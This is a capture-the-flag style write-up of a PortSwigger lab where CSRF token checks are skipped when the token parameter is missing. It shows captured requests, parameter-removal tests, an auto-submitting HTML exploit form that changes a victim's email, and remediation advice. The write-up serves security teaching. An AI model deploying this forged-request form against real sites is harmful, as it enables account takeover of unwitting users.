# CSRF Where Token Validation Depends on Token Being Present

**Difficulty:** Practitioner  
**Status:** Solved  
**Vulnerability:** Cross-Site Request Forgery (CSRF)

## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability caused by improper CSRF token validation.

The application uses a CSRF token to protect its email change functionality. However, the server only validates the token when the parameter is present in the request.

If the `csrf` parameter is completely omitted, the server skips token validation and processes the email change request.

An attacker can exploit this behavior by hosting an HTML form on an external website that automatically submits a POST request to the vulnerable endpoint.

## 2. Source & Sink Identification

**Entry Point:**
```http
POST /my-account/change-email
```

**Relevant Parameters:**

| Parameter | Purpose |
|---|---|
| `email` | New email address |
| `csrf` | CSRF protection token |

**Vulnerable Sink:**

The email change functionality is the state-changing operation. It modifies the authenticated user's account information.

## 3. Vulnerable Request Analysis

Initially, I captured the following request using Burp Suite:

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=USER_SESSION

email=abc%40gmail.com&csrf=RANDOM_CSRF_TOKEN
```

The request contained two parameters:

- `email`: The new email address.
- `csrf`: A randomly generated CSRF token.

### Token Validation Testing

I used Caido to investigate how the server handled different CSRF parameter conditions.

**Test 1: Remove the CSRF parameter**

```http
email=test1%40gmail.com
```

The application accepted the request without a CSRF token.

**Test 2: Empty CSRF parameter**

```http
email=test2%40gmail.com&csrf=
```

I also investigated an empty token parameter separately.

**Additional Observation:**

During testing, I noticed that the following request bodies also returned HTTP 302 responses:

```http
email=abdc%40gmail.com&csrf''
```

```http
email=abdc%40gmail.com&csrf""
```

These are not equivalent to `csrf=''` or `csrf=""`. Without an equals sign, the quote characters become part of the parameter name rather than its value. Therefore, the application may not recognize either as the actual `csrf` parameter.

**Important:** HTTP 302 alone does not prove that the email was changed. The resulting account state must also be checked.

### Root Cause

The server's token validation logic appears to behave conceptually like this:

```text
IF csrf parameter exists:
    Validate CSRF token
ELSE:
    Skip CSRF validation

Process email change
```

The vulnerability occurs because the server does not reject requests when the CSRF token is missing.

## 4. Proof of Concept (PoC)

After confirming that the CSRF parameter could be omitted, I created an HTML exploit on the PortSwigger Exploit Server.

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>
    <h3>Standard CSRF PoC</h3>

    <form action="https://LAB-ID.web-security-academy.net/my-account/change-email"
          method="post">

        <input type="hidden"
               name="email"
               value="attackertestcsrf@gmail.com" />

        <input type="submit" value="Submit request" />
    </form>

    <script>
        history.pushState('', '', '/');
        document.forms[0].submit();
    </script>
</body>
</html>
```

**Note:** The actual lab URL was used in the working PoC instead of `LAB-ID`.

### Exploit Execution

1. Created the HTML exploit on the Exploit Server.
2. Removed the CSRF parameter from the form.
3. Used `history.pushState('', '', '/')` to update the exploit page's browser URL.
4. Automatically submitted the form using `document.forms[0].submit()`.
5. Stored the exploit.
6. Clicked **Deliver to victim**.
7. The victim's authenticated browser submitted the request to the vulnerable endpoint.
8. The victim's email address was successfully changed.

## 5. Payload Breakdown

**HTML Form:**
```html
<form action="TARGET_URL" method="post">
```
Creates a POST request to the vulnerable endpoint.

**Hidden Email Parameter:**
```html
<input type="hidden" name="email" value="attackertestcsrf@gmail.com">
```
Specifies the attacker's chosen email address.

**Automatic Submission:**
```javascript
document.forms[0].submit();
```
Submits the form automatically without requiring the victim to click a button.

**History API:**
```javascript
history.pushState('', '', '/');
```
Changes the URL displayed in the browser's address bar to `/` relative to the exploit server's origin. It does not change the form's target URL and is not necessary for the CSRF attack itself.

## 6. Attack Flow

```text
Attacker creates malicious HTML page
              |
              v
Victim visits exploit page
              |
              v
HTML form automatically submits
              |
              v
POST /my-account/change-email
              |
              v
Browser includes victim's session cookie
              |
              v
CSRF parameter is missing
              |
              v
Server skips token validation
              |
              v
Email address is changed
              |
              v
CSRF successfully exploited
```

## 7. Impact

An attacker could potentially:

- Change a victim's account email address.
- Cause unauthorized modifications to account settings.
- Potentially facilitate account takeover if email changes affect password recovery or account verification workflows.

The actual impact depends on the application's account recovery and email verification mechanisms.

## 8. Remediation

- Require a valid CSRF token for every state-changing request.
- Reject requests when the CSRF token is missing, empty, or invalid.
- Never skip CSRF validation based on parameter presence.
- Use appropriately configured `SameSite` cookies as an additional defense.
- Validate the request's origin where appropriate.
- Consider additional re-authentication for sensitive account changes.

## 9. Key Learning Points

1. A CSRF token's presence does not guarantee effective CSRF protection.
2. The application must reject requests with missing or invalid tokens.
3. Removing the CSRF parameter is an important test during CSRF assessment.
4. HTTP 302 responses should not automatically be interpreted as successful state changes.
5. A cross-origin HTML form can submit a POST request using the victim's authenticated browser session when browser cookie policies permit it.
6. Always verify the final account state rather than relying exclusively on the HTTP response.

**Final Result:** Lab successfully solved using an automatically submitted HTML form without the CSRF parameter.
